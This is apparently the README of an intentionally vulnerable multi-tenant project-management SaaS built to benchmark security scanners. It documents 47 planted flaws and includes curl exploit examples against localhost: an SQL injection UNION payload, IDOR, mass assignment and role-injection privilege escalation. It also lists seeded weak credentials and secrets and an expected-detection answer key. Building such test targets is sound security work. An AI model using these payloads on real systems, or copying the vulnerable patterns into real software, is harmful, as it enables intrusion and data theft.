# Multi-Tenant SaaS - Vulnerable Test Application

[![Security](https://img.shields.io/badge/security-INTENTIONALLY_VULNERABLE-red)](./VULNERABILITIES.md)
[![Node.js](https://img.shields.io/badge/node.js-18.x-green)](https://nodejs.org/)
[![PostgreSQL](https://img.shields.io/badge/postgresql-15-blue)](https://www.postgresql.org/)

> ⚠️ **WARNING:** This application contains intentional security vulnerabilities for testing purposes. **DO NOT** deploy to production or expose to public networks.

## Overview

A Node.js/Express + PostgreSQL multi-tenant SaaS application with **47 intentional security vulnerabilities** designed to test AI-powered SAST+VAPT platforms. Focus areas include multi-tenancy isolation, RBAC, business logic flaws, and compliance violations.

### Business Context

**Domain:** Project Management SaaS  
**Tenancy Model:** Multi-tenant with organization-level isolation  
**Business Entities:**
- **Organization** - Primary tenant boundary
- **User** - Organization members with role-based access
- **Project** - Core business resource with budget tracking
- **ApiKey** - Programmatic access credentials

**RBAC Roles:**
- `admin` - Full organization control
- `member` - Create and manage projects
- `viewer` - Read-only access

**Subscription Tiers:** Free, Professional, Enterprise

## Architecture

```
┌─────────────────────────────────────────────────────────┐
│                    API Gateway (Express)                 │
│                  http://localhost:3000                  │
└───────────────────┬─────────────────────────────────────┘
                    │
        ┌───────────┴───────────┐
        │                       │
┌───────▼───────┐      ┌───────▼────────┐
│   JWT Auth    │      │  API Key Auth  │
│  Middleware   │      │   Middleware   │
└───────┬───────┘      └───────┬────────┘
        │                      │
        └──────────┬───────────┘
                   │
     ┌─────────────┼─────────────┐
     │             │             │
┌────▼────┐   ┌────▼────┐   ┌───▼────┐
│  Auth   │   │Projects │   │API Keys│
│ Routes  │   │ Routes  │   │ Routes │
└────┬────┘   └────┬────┘   └───┬────┘
     │             │            │
     └─────────────┼────────────┘
                   │
           ┌───────▼────────┐
           │   PostgreSQL   │
           │    Database    │
           └────────────────┘
```

## Vulnerability Categories

| Category | Count | Severity Distribution |
|----------|-------|----------------------|
| Multi-Tenancy Isolation | 12 | Critical: 10, High: 2 |
| SQL Injection | 3 | Critical: 3 |
| IDOR | 8 | Critical: 6, High: 2 |
| Mass Assignment | 4 | Critical: 3, High: 1 |
| Information Disclosure | 8 | Critical: 3, High: 5 |
| Authentication/Session | 6 | High: 6 |
| Authorization | 6 | Critical: 4, High: 2 |

**Total: 47 vulnerabilities** (18 Critical, 15 High, 10 Medium, 4 Low)

See [VULNERABILITIES.md](./VULNERABILITIES.md) for complete documentation.

## Compliance Mapping

**SOC 2:**
- CC6.1 - Logical Access Controls ❌
- CC6.2 - Multi-Tenancy Segregation ❌
- CC7.1 - System Operations ❌

**ISO 27001:**
- A.9.4.1 - Information Access Restriction ❌
- A.9.4.2 - Secure Log-on Procedures ❌
- A.12.4.1 - Event Logging ❌

**OWASP Top 10 2021:**
- A01:2021 - Broken Access Control ❌
- A02:2021 - Cryptographic Failures ❌
- A03:2021 - Injection ❌
- A05:2021 - Security Misconfiguration ❌
- A07:2021 - Identification and Authentication Failures ❌

**PCI-DSS:**
- 6.5.1 - Injection Flaws ❌
- 6.5.3 - Insecure Cryptographic Storage ❌
- 8.2.1 - Strong Cryptography ❌

## Quick Start

### Prerequisites
- Docker & Docker Compose
- curl or Postman (for testing)

### Setup

```bash
# Clone repository
cd /Users/georgemello/Desktop/Bytecompass-Code_Repos/pilot-model-spotter/vulnerable-test-apps/multi-tenant-saas

# Start application
docker-compose up --build

# Application starts on http://localhost:3000
# API Documentation: http://localhost:3000/api-docs
```

The database is automatically initialized with seed data.

### Test Credentials

| Email | Password | Role | Organization |
|-------|----------|------|--------------|
| admin@acme.com | Password123! | admin | Acme Corporation |
| member@acme.com | Password123! | member | Acme Corporation |
| viewer@acme.com | Password123! | viewer | Acme Corporation |
| admin@techstart.com | Password123! | admin | TechStart Inc |
| member@techstart.com | Password123! | member | TechStart Inc |
| admin@startup.com | Password123! | admin | Startup Labs |

## API Endpoints

### Authentication
- `POST /api/auth/login` - User login
- `POST /api/auth/register` - New user registration

### Organizations
- `GET /api/organizations` - List all organizations
- `GET /api/organizations/:id` - Get organization details
- `GET /api/organizations/:id/users` - List organization users
- `PUT /api/organizations/:id` - Update organization
- `POST /api/organizations/:id/upgrade` - Upgrade subscription

### Projects
- `GET /api/projects` - List projects
- `GET /api/projects/:id` - Get project details
- `GET /api/projects/search/:query` - Search projects
- `GET /api/projects/stats/summary` - Project statistics
- `POST /api/projects` - Create project
- `PUT /api/projects/:id` - Update project
- `DELETE /api/projects/:id` - Delete project

### API Keys
- `GET /api/apikeys` - List API keys
- `POST /api/apikeys` - Create API key
- `DELETE /api/apikeys/:id` - Revoke API key
- `GET /api/apikeys/test` - Test API key (use X-API-Key header)

### Utility
- `GET /health` - Health check
- `GET /debug/config` - Debug endpoint (leaks secrets!)
- `GET /api-docs` - Swagger UI

## Testing Examples

### Example 1: Cross-Tenant Data Leakage

```bash
# Login as Acme admin
TOKEN_A=$(curl -s -X POST http://localhost:3000/api/auth/login \
  -H "Content-Type: application/json" \
  -d '{"email":"admin@acme.com","password":"Password123!"}' | jq -r .token)

# Get ALL projects (including from other organizations!)
curl -X GET http://localhost:3000/api/projects \
  -H "Authorization: Bearer $TOKEN_A" | jq
```

**Expected Result:** Returns projects from Acme, TechStart, and Startup Labs (tenant isolation breach).

### Example 2: SQL Injection

```bash
# Exploit SQL injection in search
curl -X GET "http://localhost:3000/api/projects/search/' UNION SELECT id,name,subscription_tier,NULL,NULL,NULL,created_at FROM organizations--" \
  -H "Authorization: Bearer $TOKEN_A" | jq
```

**Expected Result:** Extracts organization data through SQL injection.

### Example 3: IDOR Attack

```bash
# Login as TechStart admin
TOKEN_B=$(curl -s -X POST http://localhost:3000/api/auth/login \
  -H "Content-Type: application/json" \
  -d '{"email":"admin@techstart.com","password":"Password123!"}' | jq -r .token)

# Get project ID from Acme
PROJECT_ID=$(curl -s -X GET http://localhost:3000/api/projects \
  -H "Authorization: Bearer $TOKEN_A" | jq -r '.projects[0].id')

# Access Acme's project using TechStart token
curl -X GET http://localhost:3000/api/projects/$PROJECT_ID \
  -H "Authorization: Bearer $TOKEN_B" | jq
```

**Expected Result:** TechStart user successfully accesses Acme's project (IDOR vulnerability).

### Example 4: Mass Assignment

```bash
# Get TechStart organization ID
ORG_B=$(curl -s -X GET http://localhost:3000/api/organizations \
  -H "Authorization: Bearer $TOKEN_B" | jq -r '.organizations[1].id')

# Acme user creates project in TechStart organization
curl -X POST http://localhost:3000/api/projects \
  -H "Authorization: Bearer $TOKEN_A" \
  -H "Content-Type: application/json" \
  -d "{\"name\":\"Injected Project\",\"organizationId\":\"$ORG_B\",\"budget\":999999}"
```

**Expected Result:** Project created in TechStart's organization by Acme user (mass assignment).

### Example 5: Privilege Escalation

```bash
# Register new user with admin role
curl -X POST http://localhost:3000/api/auth/register \
  -H "Content-Type: application/json" \
  -d '{"email":"attacker@evil.com","password":"Pass123","role":"admin","organizationName":"Evil Corp"}' | jq
```

**Expected Result:** New user created with admin privileges (role injection).

### Example 6: Environment Disclosure

```bash
# Access debug endpoint
curl -X GET http://localhost:3000/debug/config | jq
```

**Expected Result:** JWT secret and database credentials exposed.

## OpenAPI Specification

Complete API specification with business context annotations:
- **Location:** `openapi.yaml`
- **Access:** http://localhost:3000/api-docs

The OpenAPI spec includes:
- Business entity schemas
- Tenant isolation expectations
- Expected vs actual behavior for each endpoint
- Compliance context for security testing

## Database Schema

```sql
organizations (
  id UUID PRIMARY KEY,
  name VARCHAR(255),
  subscription_tier VARCHAR(50),  -- Business context
  is_active BOOLEAN,
  created_at TIMESTAMP
)

users (
  id UUID PRIMARY KEY,
  organization_id UUID,  -- Tenant boundary
  email VARCHAR(255) UNIQUE,
  password_hash VARCHAR(255),
  role VARCHAR(50),  -- RBAC context
  full_name VARCHAR(255),
  is_active BOOLEAN,
  created_at TIMESTAMP
)

projects (
  id UUID PRIMARY KEY,
  organization_id UUID,  -- Should enforce tenant isolation
  name VARCHAR(255),
  description TEXT,
  owner_id UUID,
  budget DECIMAL(10,2),  -- Sensitive business data
  status VARCHAR(50),
  created_at TIMESTAMP
)

api_keys (
  id UUID PRIMARY KEY,
  organization_id UUID,  -- Tenant context
  user_id UUID,
  key_value VARCHAR(255),  -- Sensitive credential
  key_name VARCHAR(255),
  permissions TEXT,  -- Access control context
  is_active BOOLEAN,
  created_at TIMESTAMP,
  last_used_at TIMESTAMP
)

audit_logs (
  id UUID PRIMARY KEY,
  organization_id UUID,
  user_id UUID,
  action VARCHAR(255),
  resource_type VARCHAR(100),
  resource_id UUID,
  details TEXT,
  ip_address VARCHAR(45),
  created_at TIMESTAMP
)
```

## For Security Researchers

### SAST Testing

**Recommended Tools:**
- Semgrep with custom rules
- NodeJsScan
- ESLint security plugins

**Key Patterns to Detect:**
```javascript
// SQL Injection
const query = `SELECT * FROM table WHERE field = '${userInput}'`;

// Missing Tenant Filter
SELECT * FROM projects  -- Missing: WHERE organization_id = $1

// Mass Assignment
const orgId = req.body.organizationId || req.organizationId;

// Sensitive Data Exposure
res.json({ user: { password_hash: user.password_hash } });
```

### VAPT Testing

**Test Scenarios:**
1. **Tenant Isolation:** Login with two different organization accounts, attempt cross-tenant access
2. **IDOR:** Enumerate resource IDs, attempt unauthorized access
3. **SQL Injection:** Inject payloads in search, login, and filter parameters
4. **Privilege Escalation:** Test role boundaries, attempt cross-tenant admin operations
5. **API Abuse:** Test rate limiting, large payloads, API key reuse

**Automation Scripts:**
See `tests/` directory for automated exploit scripts (coming soon).

## Files Structure

```
multi-tenant-saas/
├── src/
│   ├── config/
│   │   ├── database.js       # PostgreSQL connection
│   │   └── init-db.js        # Database initialization & seed data
│   ├── middleware/
│   │   └── auth.js           # Authentication/authorization (11 vulnerabilities)
│   ├── routes/
│   │   ├── auth.js           # Authentication endpoints (10 vulnerabilities)
│   │   ├── projects.js       # Project management (11 vulnerabilities)
│   │   ├── apikeys.js        # API key management (7 vulnerabilities)
│   │   └── organizations.js  # Organization management (8 vulnerabilities)
│   └── server.js             # Express app setup
├── docker-compose.yml        # Infrastructure setup
├── Dockerfile                # Application container
├── package.json              # Dependencies
├── openapi.yaml              # API specification with business context
├── VULNERABILITIES.md        # Complete vulnerability documentation
└── README.md                 # This file
```

## Environment Variables

```env
NODE_ENV=development
DB_HOST=postgres
DB_PORT=5432
DB_NAME=multitenant_saas
DB_USER=saas_user
DB_PASSWORD=saas_pass_123       # Weak password (intentional)
JWT_SECRET=weak_jwt_secret_12345  # Weak secret (intentional)
PORT=3000
```

## Stopping the Application

```bash
# Stop containers
docker-compose down

# Stop and remove volumes
docker-compose down -v
```

## Expected Detection Results

A properly configured SAST+VAPT platform should detect:

**By SAST:**
- All SQL injection vulnerabilities (3/3)
- Missing tenant filters (12/12)
- Sensitive data exposure patterns (8/8)
- Weak cryptography configurations (4/4)
- Mass assignment vulnerabilities (4/4)

**By VAPT:**
- Cross-tenant data access (100% of endpoints)
- IDOR vulnerabilities (8/8)
- Authentication bypasses (2/2)
- Privilege escalation paths (3/3)

**By Business Context Analysis:**
- Tenant isolation violations (mapping organization_id usage)
- RBAC boundary violations (role enforcement gaps)
- Sensitive business entity exposure (budgets, subscriptions)

## Contributing

This is a test application. Please report:
- False negatives (vulnerabilities not documented)
- False positives (documented issues that aren't exploitable)
- Additional test scenarios

## License

MIT License - For security testing purposes only.

## Disclaimer

This application is intentionally vulnerable and provided AS-IS for security testing purposes only. The authors assume no liability for misuse. Never deploy this application to production environments or public networks.

---

**Version:** 1.0.0  
**Last Updated:** 2025-11-22  
**Maintained by:** ByteCompass Security Team
